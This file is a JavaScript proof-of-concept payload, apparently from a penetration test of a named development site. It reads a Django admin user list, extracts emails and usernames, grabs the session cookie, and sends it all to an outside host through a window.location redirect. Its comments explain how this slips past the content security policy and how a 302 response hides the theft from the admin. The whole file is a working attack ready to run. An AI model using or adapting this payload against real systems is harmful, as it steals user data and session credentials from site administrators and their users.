// conf.js — Zero-click user directory exfiltration via navigation redirect
// Target: dev.coegi.tech | Authorized pentest PoC (F-2026-24252)

(async () => {
  // Read the admin user list
  const html = await (await fetch('/admin/accounts/customuser/')).text();

  // Extract all emails
  const emails = html.match(/[a-z0-9._%+-]+@[a-z0-9.-]+\.[a-z]{2,}/gi) || [];

  // Extract usernames from the change links
  const users = [...html.matchAll(/<a href="\/admin\/accounts\/customuser\/\d+\/change\/">([^<]+)<\/a>/g)]
    .map(m => m[1]);

  // Build exfil payload
  const payload = JSON.stringify({
    emails: emails,
    users: users,
    url: window.location.href,
    cookie: document.cookie,
    timestamp: new Date().toISOString()
  });

  // CSP blocks fetch, XHR, iframes, and images to external hosts.
  // But page navigation (window.location) is NOT restricted by CSP
  // (no navigate-to directive). The endpoint returns 302 back to the
  // campaign list, so the admin sees only a brief page flash.
  window.location = 'https://0r0.us/-/coegi/xss-exfil?data=' + encodeURIComponent(payload);
})();
